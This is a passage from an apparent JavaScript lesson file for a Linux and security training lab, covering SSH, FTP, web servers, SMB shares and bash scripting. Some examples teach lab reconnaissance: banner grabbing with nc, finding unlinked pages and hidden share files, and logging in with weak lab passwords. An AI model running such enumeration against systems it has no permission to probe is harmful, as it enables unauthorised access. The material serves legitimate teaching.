      'Installing a service doesn’t start it. Start it, then check it with `netstat`.',
      '`LISTEN` means waiting for clients, not that anyone is connected.',
      'If ping fails, fix the network first: every service will look broken until you do.',
      'Only scan machines you own or have permission to test. A port scan of someone else’s machine can be against the law.',
      'Plain `nmap` checks 1,000 ports, not all of them. A service on an unusual port only shows up with `-p-`.',
    ],
  },

  // ---------------------------------------------------------------- 24
  {
    id: 'ssh',
    num: '24',
    label: 'SSH',
    group: 'services',
    icon: 'M8 15a4 4 0 1 1 3.9-5H21v3h-2v2h-3v-2h-4.1A4 4 0 0 1 8 15z',
    title: 'Remote shell with SSH',
    lead: 'SSH gives you a shell on another machine, encrypted end to end, on port 22. Here the other machine is this one: `localhost`. Passwords are each user’s own name.',
    ref: [
      ['ssh user@host', 'Log in as that user; asks for their password'],
      ['ssh -p 2222 user@host', 'A server on another port'],
      ['ssh -i keyfile user@host', 'Prove who you are with a private key instead of a password'],
      ["ssh user@host 'command'", 'Run one command remotely, then disconnect'],
      ['exit', 'End the session: “Connection to host closed.”'],
      ['Permission denied (publickey,password)', 'Login refused; lists the methods the server accepts'],
      ['Are you sure you want to continue connecting?', 'First visit: `yes` saves the host key in ~/.ssh/known_hosts'],
      ['md5sum file', '32-hex fingerprint: same bytes, same hash'],
      ['/etc/ssh/sshd_config', 'Server settings: `Port`, `PasswordAuthentication`, `PubkeyAuthentication`'],
      ['sudo apt install openssh-server', 'Kali: install the server, then `sudo systemctl start ssh`'],
      ['Accepted password for USER from IP', 'auth.log: a successful SSH login'],
      ['Failed password for USER from IP', 'auth.log: a wrong password'],
    ],
    examples: [
      {
        title: 'Log in and look around',
        code: `ssh bob@localhost
whoami
ls
exit`,
        passwords: ['bob'],
        out: `bob@localhost's password: 
bob
DATA  ssh_note.txt  todo.txt
logout
Connection to localhost closed.`,
        note: 'The password doesn’t echo. After login the prompt says `bob@alpine`: every command runs as bob until `exit`.',
      },
      {
        title: 'Read a file, then fingerprint another',
        code: `ssh bob@localhost 'cat ssh_note.txt; md5sum DATA/badge.jpg'`,
        passwords: ['bob'],
        out: `bob@localhost's password: 
SSH note: everything in this session travels encrypted.
dbf5635945f93317a314c497c5b82ab6  DATA/badge.jpg`,
        note: 'An image can’t be read as text, but its MD5 hash proves which file it is. Change one byte and the hash changes completely.',
      },
      {
        title: 'A wrong password',
        code: `ssh bob@localhost`,
        passwords: ['bobby', 'bobby', 'bobby'],
        out: `bob@localhost's password: 
Permission denied, please try again.
bob@localhost's password: 
Permission denied, please try again.
bob@localhost's password: 
bob@localhost: Permission denied (publickey,password,keyboard-interactive).`,
        note: 'Three tries, then the server gives up. It never says whether the user or the password was wrong.',
      },
      {
        title: 'A key-only account',
        code: `ssh grace@localhost`,
        out: `grace@localhost: Permission denied (publickey,keyboard-interactive).`,
        note: 'Only `publickey` is listed: grace’s account doesn’t accept passwords at all.',
      },
      {
        title: 'Log in with a key',
        code: `ls -l ~/Downloads/id_grace
ssh -i ~/Downloads/id_grace grace@localhost whoami`,
        out: `-rw------- 1 student student 399 Dec  1 09:00 /home/student/Downloads/id_grace
grace`,
        note: 'No password prompt: the key answered the server’s challenge. ssh refuses a key file other users can read, so keep it at 600.',
      },
      {
        title: 'Grab the SSH banner',
        code: `echo | nc localhost 22`,
        out: `SSH-2.0-OpenSSH_9.6
Invalid SSH identification string.`,
        note: '`SSH-2.0` is the protocol version, `OpenSSH_9.6` the server software, sent before any login. nc’s empty line isn’t valid SSH, so the server complains and hangs up.',
      },
      {
        title: 'The server’s settings',
        code: `grep -E '^#?(Port|PasswordAuthentication|PubkeyAuthentication) ' /etc/ssh/sshd_config
tail -n 2 /etc/ssh/sshd_config`,
        out: `#Port 22
#PubkeyAuthentication yes
#PasswordAuthentication yes
Match User grace
	PasswordAuthentication no`,
        note: 'A `#` line shows the default without setting it. The `Match` block turns passwords off for grace only.',
      },
      {
        title: 'Logins in auth.log',
        code: `ssh bob@localhost true
sudo grep -o 'Accepted password for [a-z]* from [0-9.]*' /var/log/auth.log | tail -n 1`,
        passwords: ['bob', 'student'],
        out: `bob@localhost's password: 
[sudo] password for student: 
Accepted password for bob from 127.0.0.1`,
        note: 'Every SSH login is a line in /var/log/auth.log; wrong passwords show up as `Failed password for bob`. `grep -o` drops the time and PID, `tail -n 1` keeps the newest.',
      },
    ],
    traps: [
      'After login, commands run on the remote machine. Check the hostname in the prompt before you type.',
      '`Permission denied` means the server refused the credentials, not that the connection failed.',
      'A private key is as good as a password: anyone with the file can log in.',
      'Editing sshd_config changes nothing until the SSH service restarts.',
      'MD5 is fine for checking a file hasn’t changed, not for storing passwords.',
    ],
  },

  // ---------------------------------------------------------------- 25
  {
    id: 'ftp',
    num: '25',
    label: 'FTP',
    group: 'services',
    icon: 'M8 4v14M4 14l4 4 4-4M16 20V6M12 10l4-4 4 4',
    title: 'File transfer with FTP',
    lead: 'FTP moves files over port 21 and sends everything, password included, as plain text. Every reply from the server starts with a three-digit code.',
    ref: [
      ['ftp host', 'Connect, then answer the Name and Password prompts'],
      ['ls · cd · get file · put file · bye', 'Commands at the `ftp>` prompt'],
      ['220', 'Service ready: the banner, sent before you log in'],
      ['331', 'Username accepted, send the password'],
      ['230', 'Login successful'],
      ['530', 'Login incorrect'],
      ['221', 'Goodbye'],
      ['nc host 21', 'Read the banner without logging in'],
      ['ftp://host', 'Browser or file manager: same login, same plain text'],
      ['/etc/vsftpd.conf', 'vsftpd settings: `anonymous_enable`, `local_enable`, `write_enable`'],
      ['OK LOGIN / FAIL LOGIN', 'Lines in /var/log/vsftpd.log, with the user and client IP'],
      ['sudo apt install vsftpd', 'Kali: install the server, then `sudo systemctl start vsftpd`'],
    ],
    examples: [
      {
        title: 'The FTP banner',
        code: `echo QUIT | nc localhost 21`,
        out: `220 (vsFTPd 3.0.5)
221 Goodbye.`,
        note: '220 and the software version arrive before any username. vsFTPd 3.0.5 is a version you can look up.',
      },
      {
        title: 'A login, code by code',
        code: `printf 'user diana diana\\nbye\\n' | ftp -nv localhost`,
        out: `Connected to localhost.
220 (vsFTPd 3.0.5)
331 Please specify the password.
230 Login successful.
221 Goodbye.`,
        note: '`-n` skips the automatic login, `-v` prints every reply. 220 ready → 331 send the password → 230 logged in → 221 goodbye.',
      },
      {
        title: 'A wrong FTP password',
        code: `printf 'user diana nope\\nbye\\n' | ftp -nv localhost`,
        out: `Connected to localhost.
220 (vsFTPd 3.0.5)
331 Please specify the password.
530 Login incorrect.
Login failed.
221 Goodbye.`,
        note: '530 instead of 230. The username was accepted (331); the password wasn’t.',
      },
      {
        title: 'An interactive session',
        code: `ftp localhost
diana
diana
ls
cd Pictures
get banner.jpg
bye`,
        check: false,
        setup: false,
        out: `Connected to localhost.
220 (vsFTPd 3.0.5)
Name (localhost:student): diana
331 Please specify the password.
Password:
230 Login successful.
ftp> ls
200 PORT command successful. Consider using PASV.
150 Here comes the directory listing.
drwxr-xr-x    2 1002     1002            0 Dec 01 09:00 Pictures
-rw-r--r--    1 1002     1002           37 Dec 01 09:00 report.txt
226 Directory send OK.
ftp> cd Pictures
250 Directory successfully changed.
ftp> get banner.jpg
200 PORT command successful. Consider using PASV.
150 Opening BINARY mode data connection for banner.jpg (32 bytes).
226 Transfer complete.
32 bytes received in 0.0177 seconds (1.76 kbytes/s)
ftp> bye
221 Goodbye.`,
        note: 'Lines 2 and 3 answer the Name and Password prompts. The password doesn’t echo, but it crossed the network as plain text. `get` saved banner.jpg in the folder you started ftp from.',
      },
      {
        title: 'List and download without the prompt',
        code: `curl -s ftp://localhost/ -u diana:diana
curl -s ftp://localhost/report.txt -u diana:diana`,
        out: `drwxr-xr-x    2 1002     1002            0 Dec 01 09:00 Pictures
-rw-r--r--    1 1002     1002           37 Dec 01 09:00 report.txt
Q4 report draft: numbers due Friday.`,
        note: 'curl speaks FTP too: a folder URL lists it, a file URL prints the file.',
      },
      {
        title: 'Is anonymous login allowed?',
        code: `sudo grep -E '^(anonymous|local|write)_enable' /etc/vsftpd.conf`,
        out: `[sudo] password for student: 
anonymous_enable=NO
local_enable=YES
write_enable=YES`,
        note: '`anonymous_enable=NO`: no login without a real account. YES would let anyone in. The file is root-only (600), hence sudo.',
      },
      {
        title: 'Who logged in over FTP?',
        code: `sudo grep LOGIN /var/log/vsftpd.log | cut -d']' -f2-`,
        out: ` [diana] OK LOGIN: Client "127.0.0.1"
 [diana] FAIL LOGIN: Client "127.0.0.1"
 [diana] OK LOGIN: Client "127.0.0.1"
 [diana] OK LOGIN: Client "127.0.0.1"`,
        note: 'vsftpd keeps its own log: one line per login made in the examples above. `cut` drops the date and PID, leaving the user, the result and the client IP.',
      },
    ],
    traps: [
      'Anyone capturing the traffic can read an FTP password. Use SSH (sftp, scp) for anything that matters.',
      'The 220 banner tells strangers which server software and version you run.',
      '`anonymous_enable=YES` lets anyone log in without a password.',
      'FTP logins go to /var/log/vsftpd.log, not auth.log.',
    ],
  },

  // ---------------------------------------------------------------- 26
  {
    id: 'web',
    num: '26',
    label: 'Web servers',
    group: 'services',
    icon: 'M12 3a9 9 0 1 0 0 18 9 9 0 0 0 0-18zM3 12h18M12 3c3.5 3.5 3.5 14.5 0 18M12 3c-3.5 3.5-3.5 14.5 0 18',
    title: 'Web servers and page source',
    lead: 'A web server answers HTTP requests on port 80: ask for a path, get a file. `curl` prints exactly what the server sent, which is what View Page Source shows.',
    ref: [
      ['http://IP/', 'No domain needed: the browser adds port 80'],
      ['http://IP/page.html', 'Any file on the server, linked or not'],
      ['404 Not Found', 'The server is up; that file isn’t there. Section 31 tests a list of names in a loop'],
      ['curl URL', 'Print the page source'],
      ['curl -I URL', 'Headers only: status line, Server software'],
      ['view-source:URL / Ctrl + U', 'The same source in a browser'],
      ['<!DOCTYPE html>', 'First line of a normal HTML page'],
      ['<!-- … -->', 'HTML comment: hidden on the page, visible in the source'],
      ['Right-click → Inspect', 'DevTools: the live page; edits are local and vanish on reload'],
      ['disabled', 'Attribute that greys out a button; deleting it changes only your tab'],
      ['python3 -m http.server 7000', 'Serve the current folder (default port 8000; Kali: `python`)'],
      ['/var/www/html', 'Apache’s document root: index.html is the homepage'],
      ['/var/log/apache2/access.log', 'One line per request: IP, time, path, status'],
      ['sudo apt install apache2', 'Kali: install, then `sudo systemctl start apache2`'],
    ],
    examples: [
      {
        title: 'Fetch the homepage',
        code: `curl http://localhost`,
        out: `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>LX Lab intranet</title>
</head>
<body>
  <h1>LX Lab intranet</h1>
  <p>Welcome to the lab web server.</p>
  <p><a href="about.html">About the lab</a> · <a href="button.html">Reports</a></p>
</body>
</html>`,
        note: 'No file name asked for, so Apache sent index.html.',
      },
      {
        title: 'Just the headers',
        code: `curl -sI http://localhost | grep -E '^(HTTP|Server)'`,
        out: `HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)`,
        note: 'The `Server` header names the software, like a banner.',
      },
      {
        title: 'The first line of the source',
        code: `curl -s http://localhost | head -n 1`,
        out: `<!DOCTYPE html>`,
      },
      {
        title: 'Comments are in the source',
        code: `curl -s http://localhost/about.html | grep '<!--'`,
        out: `  <!-- TODO: delete staff-old.html before launch, it still lists everyone's extension -->`,
        note: 'The browser hides comments; the file still carries them to every visitor.',
      },
      {
        title: 'A page nobody linked to',
        code: `curl -s http://localhost/staff-old.html | grep '<p>'`,
        out: `  <p>diana · ext 1002 · analyst</p>
  <p>grace · ext 1004 · auditor</p>`,
        note: 'No menu points here. The comment gave the name away, and that was enough.',
      },
      {
        title: 'A page that isn’t there',
        code: `curl -s -o /dev/null -w '%{http_code}\\n' http://localhost/admin.html`,
        out: `404`,
        note: '`-o /dev/null` throws the page away, `-w` prints the status code. 404 still proves the server is up.',
      },
      {
        title: 'Find the disabled button',
        code: `curl -s http://localhost/button.html | grep disabled`,
        out: `  <button id="download" disabled>Download report</button>`,
        note: 'In DevTools, deleting `disabled` makes the button clickable in your tab only. The server’s file is unchanged.',
      },
      {
        title: 'Apache’s files on disk',
        code: `ls /var/www/html
curl -s http://localhost/files/ | grep -o '<title>.*</title>'`,
        out: `about.html  button.html  files  index.html  staff-old.html
<title>Index of /files</title>`,
        note: 'files/ has no index.html, so Apache lists the folder instead.',
      },
      {
        title: 'Who asked for what?',
        code: `sudo tail -n 3 /var/log/apache2/access.log | cut -d' ' -f1,6-9`,
        out: `[sudo] password for student: 
::1 "GET /admin.html HTTP/1.1" 404
::1 "GET /button.html HTTP/1.1" 200
::1 "GET /files/ HTTP/1.1" 200`,
        note: 'Client IP, request (method and path), status code, size. One line per request.',
      },
      {
        title: 'Download with wget: a page, and one that isn’t there',
        code: `mkdir -p /tmp/get && cd /tmp/get
wget -q http://localhost/ && ls
wget http://localhost/nope.txt 2>&1 | grep -o 'ERROR.*'`,
        out: `index.html
ERROR 404: Not Found.`,
        note: 'An address with no file name saves the homepage as `index.html`. A missing file gives a 404 and saves nothing. `-q` hides the progress lines.',
      },
      {
        title: 'Serve a folder with Python',
        code: `cd ~/webfiles/drop
python3 -m http.server 7000 &
sleep 15
curl -s http://localhost:7000/ | grep '<li>'
kill %1`,
        check: false,
        setup: false,
        out: `[1] 1893
Serving HTTP on 0.0.0.0 port 7000 (http://0.0.0.0:7000/) ...
127.0.0.1 - - [21/Dec/2026 07:56:43] "GET / HTTP/1.1" 200 -
<li><a href="list.txt">list.txt</a></li>
<li><a href="notes.txt">notes.txt</a></li>`,
        note: 'drop/ has no index.html, so the server lists its files. `&` runs the server in the background; it takes a few seconds to start in this emulator. Each request is logged. Kali: `python -m http.server`.',
      },
      {
        title: 'A folder with index.html',
        code: `cd ~/webfiles/site
python3 -m http.server 7001 &
sleep 15
curl -s http://localhost:7001/
kill %1`,
        check: false,
        setup: false,
        out: `[1] 1911
Serving HTTP on 0.0.0.0 port 7001 (http://0.0.0.0:7001/) ...
127.0.0.1 - - [21/Dec/2026 07:57:03] "GET / HTTP/1.1" 200 -
<!DOCTYPE html>
<html lang="en">
<head><meta charset="utf-8"><title>My site</title></head>
<body><h1>I am index.html</h1></body>
</html>`,
        note: 'With index.html in the folder, the server sends the page instead of a listing. In the foreground, stop the server with Ctrl + C.',
      },
    ],
    traps: [
      'A page with no link to it is still reachable by anyone who guesses or finds its name.',
      'Nothing in an HTML comment is secret: every visitor downloads it.',
      'Editing a page in DevTools changes only your browser tab, never the server.',
      'No index.html means a directory listing: every file in the folder is on show.',
      '`python -m http.server` has no login and no encryption. Stop it when you’re done.',
    ],
  },

  // ---------------------------------------------------------------- 27
  {
    id: 'smb',
    num: '27',
    label: 'SMB shares',
    group: 'services',
    icon: 'M3 6h7l2 2h9v11H3zM9 14h6M12 11v6',
    title: 'File sharing with SMB',
    lead: 'SMB shares folders over port 445; Samba is the Linux server. One server can offer several shares, each with its own login.',
    ref: [
      ['smbclient -L //host -N', 'List the shares, no password (`-N`)'],
      ['smbclient //host/share -N', 'Open a share as a guest'],
      ['smbclient //host/share -U user', 'Log in as a user (asks for the password)'],
      ['-U user%password', 'Password inline: no prompt, but it lands in your shell history'],
      ["-c 'ls; get file'", 'Run share commands, then exit'],
      ['smb: \\> ls · cd · get · put · help · exit', 'Commands inside a session'],
      ['\\\\host\\share', 'The same share in Windows Explorer or a file manager'],
      ['A · D · H', 'File attributes: archive, directory, hidden'],
      ['NT_STATUS_ACCESS_DENIED', 'This user isn’t allowed on this share'],
      ['NT_STATUS_LOGON_FAILURE', 'Wrong username or password'],
      ['445 (139)', 'SMB ports: 139 is the older NetBIOS transport'],
    ],
    examples: [
      {
        title: 'What shares are there?',
        code: `smbclient -L //localhost -N`,
        out: `
	Sharename       Type      Comment
	---------       ----      -------
	Public          Disk      Open to everyone
	HR              Disk      HR documents
	USB             Disk      Backup drive
	Finance         Disk      Finance team
	IPC$            IPC       IPC Service (LX Lab file server)
SMB1 disabled -- no workgroup available`,
        note: 'Four shares plus IPC$, the server’s own. Listing them proves nothing about opening them. The SMB1 line only means the old NetBIOS browsing is off.',
      },
      {
        title: 'The open share',
        code: `smbclient //localhost/Public -N -c 'ls'`,
        out: `  .                                   D        0  Tue Dec  1 09:00:00 2026
  ..                                  D        0  Tue Dec  1 09:00:00 2026
  welcome.txt                         N       64  Tue Dec  1 09:00:00 2026

		1048576 blocks of size 1024. 524288 blocks available`,
        note: 'No password needed. Guest access on a real server is worth reporting.',
      },
      {
        title: 'A share that wants a login',
        code: `smbclient //localhost/HR -N -c 'ls'`,
        out: `tree connect failed: NT_STATUS_ACCESS_DENIED`,
      },
      {
        title: 'Log in to a share',
        code: `smbclient //localhost/HR -U diana%diana -c 'ls'`,
        out: `  .                                   D        0  Tue Dec  1 09:00:00 2026
  ..                                  D        0  Tue Dec  1 09:00:00 2026
  Contracts                           D        0  Tue Dec  1 09:00:00 2026
  policy.txt                          N       45  Tue Dec  1 09:00:00 2026

		1048576 blocks of size 1024. 524288 blocks available`,
      },
      {
        title: 'One login doesn’t open every share',
        code: `smbclient //localhost/Finance -U diana%diana -c 'ls'`,
        out: `tree connect failed: NT_STATUS_ACCESS_DENIED`,
        note: 'diana is valid on HR and USB, not on Finance. Test each share on its own.',
      },
      {
        title: 'Dig through folders',
        code: `smbclient //localhost/USB -U diana%diana -c 'ls; cd Personal; ls; cd 2026; ls'`,
        out: `  .                                   D        0  Tue Dec  1 09:00:00 2026
  ..                                  D        0  Tue Dec  1 09:00:00 2026
  Personal                            D        0  Tue Dec  1 09:00:00 2026

		1048576 blocks of size 1024. 524288 blocks available
  .                                   D        0  Tue Dec  1 09:00:00 2026
  ..                                  D        0  Tue Dec  1 09:00:00 2026
  2026                                D        0  Tue Dec  1 09:00:00 2026

		1048576 blocks of size 1024. 524288 blocks available
  .                                   D        0  Tue Dec  1 09:00:00 2026
  ..                                  D        0  Tue Dec  1 09:00:00 2026
  backup-notes.txt                    N       47  Tue Dec  1 09:00:00 2026

		1048576 blocks of size 1024. 524288 blocks available`,
        note: 'List, step into the folder you see, list again.',
      },
      {
        title: 'Hidden, not protected',
        code: `smbclient //localhost/Finance -U grace%grace -c 'ls'`,
        out: `  .                                   D        0  Tue Dec  1 09:00:00 2026
  ..                                  D        0  Tue Dec  1 09:00:00 2026
  .payroll.txt                        H       53  Tue Dec  1 09:00:00 2026
  budget.txt                          N       23  Tue Dec  1 09:00:00 2026

		1048576 blocks of size 1024. 524288 blocks available`,
        note: '`H` marks a hidden file. File managers skip it; smbclient lists it.',
      },
      {
        title: 'Download from a share',
        code: `smbclient //localhost/Finance -U grace%grace -c 'get .payroll.txt' 2> /dev/null
cat .payroll.txt`,
        cwd: '~/Downloads',
        out: `Payroll export. Hidden is not the same as protected.`,
        note: '`get` saves into the folder you started smbclient from.',
      },
    ],
    traps: [
      'A share you can see in the list may still refuse you: listing isn’t access.',
      'Each share has its own users. A login that works on one may fail on the next.',
      'A dot at the start of a name hides a file from browsing, not from anyone who looks.',
      '`-U user%password` puts the password in your shell history. Leave it out to be prompted.',
    ],
  },

  // ---------------------------------------------------------------- 28
  {
    id: 'scripts',
    num: '28',
    label: 'Writing and running scripts',
    group: 'scripting',
    icon: 'M6 3h9l4 4v14H6zM9 12l2 2-2 2M13 16h3',
    title: 'Writing and running scripts',
    lead: 'A script is a text file of commands that bash runs from top to bottom. If a command works at the prompt, it works in a script.',
    ref: [
      ['#!/bin/bash', 'Shebang: first line, first column. Names the program that runs the file'],
      ['# text', 'Comment: bash skips it'],
      ['nano script.sh', 'Write or edit a script'],
      ['bash script.sh', 'Run it. Needs only read permission'],
      ['chmod +x script.sh', 'Allow it to run as a program (section 10)'],
      ['./script.sh', 'Run it as a program. Needs `x` and a working shebang'],
      ['echo "text"', 'Print a line'],
      ['command > file', 'Write the output to a file, replacing what was there'],
      ['command >> file', 'Add the output to the end of a file'],
      ['command &', 'Run in the background and give the prompt back'],
      ['jobs  /  kill %1', 'List background jobs / stop job 1'],
    ],
    examples: [
      {
        title: 'Read a script, then run it',
        script: 'hello.sh',
        code: `bash hello.sh`,
        cwd: '~/scripts',
        out: `Hello from a script
student
/home/student/scripts`,
        note: 'The shebang and the comment print nothing. The three commands run in order.',
      },
      {
        title: 'Two ways to run it',
        code: `./hello.sh
chmod +x hello.sh
./hello.sh`,
        cwd: '~/scripts',
        out: `-bash: ./hello.sh: Permission denied
Hello from a script
student
/home/student/scripts`,
        note: '`./` needs the `x` bit. `bash hello.sh` worked without it, because bash only had to read the file.',
      },
      {
        title: 'Why the ./ matters',
        code: `hello.sh`,
        cwd: '~/scripts',
        out: `-bash: hello.sh: command not found`,
        note: 'Without `./` the shell only looks in the folders listed in `$PATH`, and this folder isn’t one of them.',
      },
      {
        title: 'A shebang with a typo',
        script: 'badpath.sh',
        code: `./badpath.sh
bash badpath.sh`,
        cwd: '~/scripts',
        out: `-bash: ./badpath.sh: cannot execute: required file not found
The commands are fine, the first line is not`,
        note: 'The missing file is `/bin/bsh`, not the script. Naming bash yourself skips the shebang.',
      },
      {
        title: 'Replace or add',
        code: `echo "first" > log.txt
echo "second" > log.txt
echo "third" >> log.txt
cat log.txt`,
        cwd: '~/scripts',
        out: `second
third`,
        note: '`>` wiped “first” without asking. `>>` kept “second”.',
      },
      {
        title: 'Run something in the background',
        code: `sleep 60 &
jobs
kill %1`,
        check: false,
        setup: false,
        out: `[1] 1893
[1]+  Running                 sleep 60 &`,
        note: 'The number after `[1]` is the PID. Without `&` the prompt would be gone for a minute.',
      },
      {
        title: 'One failed line doesn’t stop the rest',
        script: 'order.sh',
        code: `bash order.sh; echo "status: $?"`,
        cwd: '~/scripts',
        out: `1. Starting
cat: missing.txt: No such file or directory
2. Still going
status: 0`,
        note: 'Line 3 failed, line 4 still ran, and the script reported success (`0`). Section 33 shows how to make it stop.',
      },
    ],
    traps: [
      '`Permission denied` means the `x` bit is missing. `command not found` usually means you forgot `./`.',
      'Nothing may come before `#!`: a space or an empty line turns the shebang into a plain comment.',
      '`>` empties the file before the command runs. Use `>>` for anything you want to keep.',
      'A success message at the end proves nothing if the script never checked the steps before it.',
    ],
  },

  // ---------------------------------------------------------------- 29
  {
    id: 'variables',
    num: '29',
    label: 'Variables and input',
    group: 'scripting',
    icon: 'M8 4H5v16h3M16 4h3v16h-3M10 9l4 6M14 9l-4 6',
    title: 'Variables, input and arguments',
    lead: 'A variable is a name for a value. Set it with `name=value`, use it with `$name`. The value can be typed in the script, taken from a command, asked for, or given on the command line.',
    ref: [
      ['name=Alice', 'Set a variable: no `$`, no spaces around `=`'],
      ['name="Alice Smith"', 'Quote a value that has spaces'],
      ['echo "$name"', 'Use it: the `$` fetches the value'],
      ['"$name"  vs  \'$name\'', 'Double quotes fetch the value, single quotes print `$name`'],
      ['today=$(date)', 'Command substitution: keep a command’s output'],
      ['read name', 'Wait for the user to type a line, store it in `name`'],
      ['read first last', 'First word in `first`, the rest in `last`'],
      ['$1  $2  $3', 'First, second, third argument'],
      ['$0', 'The script’s own name'],
      ['$#  /  $@', 'How many arguments / all of them'],
      ['target=$2', 'Give an argument a readable name'],
    ],
    examples: [
      {
        title: 'Set it, then use it',
        code: `name=Alice
echo "Hello, $name"
echo "Hello, name"`,
        out: `Hello, Alice
Hello, name`,
        note: 'No `$`, no lookup: the last line prints the word itself.',
      },
      {
        title: 'No spaces around =',
        code: `name = Alice`,
        out: `-bash: name: command not found`,
        note: 'With spaces, bash takes `name` for a command and `=` for its first argument.',
      },
      {
        title: 'Double or single quotes',
        code: `name="Alice Smith"
echo "I am $name"
echo 'I am $name'`,
        out: `I am Alice Smith
I am $name`,
      },
      {
        title: 'Keep a command’s output',
        script: 'sysinfo.sh',
        code: `bash sysinfo.sh`,
        cwd: '~/scripts',
        out: `User:    student
Address: 192.168.86.100 
The log holds 5415 events`,
        note: 'Read `$(…)` as “run this and give me what it printed”.',
      },
      {
        title: 'Ask the user',
        script: 'ask.sh',
        code: `printf 'Alice\\n30\\n' | bash ask.sh`,
        cwd: '~/scripts',
        out: `What is your name?
How old are you?
Hello, Alice. You are 30.`,
        note: 'Here `printf` types the two answers. Run `bash ask.sh` on its own to type them yourself.',
      },
      {
        title: 'Arguments by position',
        script: 'args.sh',
        code: `bash args.sh nmap 192.168.86.1 quick`,
        cwd: '~/scripts',
        out: `Script name $0: args.sh
First       $1: nmap
Second      $2: 192.168.86.1
Third       $3: quick
How many    $#: 3
All of them $@: nmap 192.168.86.1 quick`,
        note: '`$1` is the first word after the script’s name. The word `bash` isn’t counted.',
      },
      {
        title: 'Where does a script use its arguments?',
        code: `grep -n '=$[1-9]' scanner.sh`,
        cwd: '~/scripts',
        out: `8:tool=$1
9:target=$2
10:mode=$3`,
        note: 'A good script renames its arguments near the top. These lines tell you what each one is for. Section 30 runs it.',
      },
    ],
    traps: [
      '`read $name` is wrong: `read` wants the name of the variable, so no `$`.',
      'A script that seems frozen may be waiting at a `read`. Type something and press Enter.',
      'Names are case-sensitive: `$Name` and `$name` are two variables.',
      'A misspelled variable isn’t an error. Bash quietly uses an empty value.',
    ],
  },

  // ---------------------------------------------------------------- 30
  {
    id: 'conditions',
    num: '30',
    label: 'Conditions and case',
    group: 'scripting',
    icon: 'M12 3v5M12 8l-6 5v8M12 8l6 5v8',
    title: 'Making decisions with if and case',
    lead: '`if` runs commands only when a test passes. `case` compares one value with a list of patterns and runs the first match.',
    ref: [
      ['if [ test ]; then … fi', 'Run the commands only if the test is true'],
      ['else  /  elif [ test ]; then', 'Otherwise / otherwise, if this other test is true'],
      ['[ "$a" == "$b" ]', 'Same text (`!=` different)'],
      ['[ "$n" -eq 5 ]', 'Same number (`-ne` different)'],
      ['-lt  -le  -gt  -ge', 'Less, less or equal, greater, greater or equal'],
      ['[ -z "$a" ]', 'Empty'],
      ['[ -f path ]  /  [ -d path ]', 'Is a file / is a folder'],
      ['case "$x" in … esac', 'Compare `$x` with patterns, top to bottom'],
      ['red|crimson) … ;;', 'One branch for two values; `;;` ends it'],
      ['*) … ;;', 'Anything else. Put it last'],
    ],
    examples: [
      {
        title: 'Compare numbers',
        script: 'age.sh',
        code: `bash age.sh 20
bash age.sh 15`,
        cwd: '~/scripts',
        out: `20: come in
15: too young`,
      },
      {
        title: 'Compare text',
        script: 'gate.sh',
        code: `echo "letmein" | bash gate.sh
echo "opensesame" | bash gate.sh`,
        cwd: '~/scripts',
        out: `Password?
Wrong password
Password?
FLAG{the_check_passed}`,
        note: 'Anyone who can read the script can read the password: try `cat gate.sh`.',
      },
      {
        title: 'File, folder or nothing',
        script: 'filetype.sh',
        code: `bash filetype.sh /etc
bash filetype.sh /etc/passwd
bash filetype.sh /etc/nothing`,
        cwd: '~/scripts',
        out: `/etc is a folder
/etc/passwd is a file
/etc/nothing does not exist`,
      },
      {
        title: 'The spaces inside [ ] are required',
        code: `x=5
if [$x -eq 5 ]; then echo "five"; fi
if [ $x -eq 5 ]; then echo "five"; fi`,
        out: `-bash: [5: command not found
five`,
        note: '`[` is a command. Without the space bash looks for a command called `[5`.',
      },
      {
        title: 'Quote the variable',
        code: `name=
if [ $name == Alice ]; then echo "hi"; else echo "no"; fi
if [ "$name" == Alice ]; then echo "hi"; else echo "no"; fi`,
        out: `-bash: [: ==: unary operator expected
no
no`,
        note: 'Empty and unquoted, `$name` disappears and leaves `[ == Alice ]`. The quotes keep an empty value in place.',
      },
      {
        title: 'Pick a branch with case',
        script: 'fruit.sh',
        code: `bash fruit.sh cherry
bash fruit.sh banana
bash fruit.sh Banana`,
        cwd: '~/scripts',
        out: `Red fruit
Yellow fruit
I don't know Banana`,
        note: 'Patterns are case-sensitive, so `Banana` falls through to `*)`.',
      },
      {
        title: 'One word changes what a script does',
        script: 'scanner.sh',
        code: `bash scanner.sh nmap localhost quick
bash scanner.sh nmap localhost fast
bash scanner.sh`,
        cwd: '~/scripts',
        out: `22/tcp open  ssh
80/tcp open  http
Unknown mode: fast
Usage: bash scanner.sh tool target quick|full`,
        note: 'The third argument reaches `case` as `$mode` and picks the ports. Try it with `full`.',
      },
    ],
    traps: [
      '`==` compares text and `-eq` compares numbers. `-eq` on words fails with “integer expression expected”.',
      'Every `if` needs a `fi` and every `case` an `esac`.',
      '`then` goes on its own line or after a `;`, never straight after `]`.',
      'Leaving out `;;` between two branches is a syntax error: nothing in the `case` runs.',
      '`*)` matches everything, so any branch below it can never run.',
    ],
  },

  // ---------------------------------------------------------------- 31
  {
    id: 'loops',
    num: '31',
    label: 'Loops',
    group: 'scripting',
    icon: 'M4 12a8 8 0 0 1 14-5l2 2M20 4v5h-5M20 12a8 8 0 0 1-14 5l-2-2M4 20v-5h5',
    title: 'Repeating with for and while',
    lead: '`for` runs its commands once for each item in a list. `while` keeps going as long as a test is true.',
    ref: [
      ['for x in a b c; do … done', 'Once per item, with the item in `$x`'],
      ['for i in {1..5}', 'The numbers 1 to 5'],
      ['for f in *.log', 'Every file whose name ends in .log'],
      ['for w in $(cat list.txt)', 'Every word in a file'],
      ['while [ $i -le 5 ]; do … done', 'Repeat while the test is true'],
      ['while read -r line; do … done < file', 'Once per line of a file'],
      ['i=$((i + 1))', 'Add 1 to a counter'],
      ['((i++))', 'The same, shorter'],
      ['Ctrl + C', 'Stop a loop that won’t end'],
    ],
    examples: [
      {
        title: 'Once per item',
        code: `for i in 1 2 3; do echo "Pass $i"; done
for color in red green blue; do echo "Color: $color"; done`,
        out: `Pass 1
Pass 2
Pass 3
Color: red
Color: green
Color: blue`,
        note: 'The list can be numbers, words or file names.',
      },
      {
        title: 'Count down with while',
        script: 'countdown.sh',
        code: `bash countdown.sh`,
        cwd: '~/scripts',
        out: `Count: 3
Count: 2
Count: 1
Done, count is now 0`,
        note: 'The loop stops when the test fails, at 0. Without the `count=` line it would never stop.',
      },
      {
        title: 'Do the same to every file',
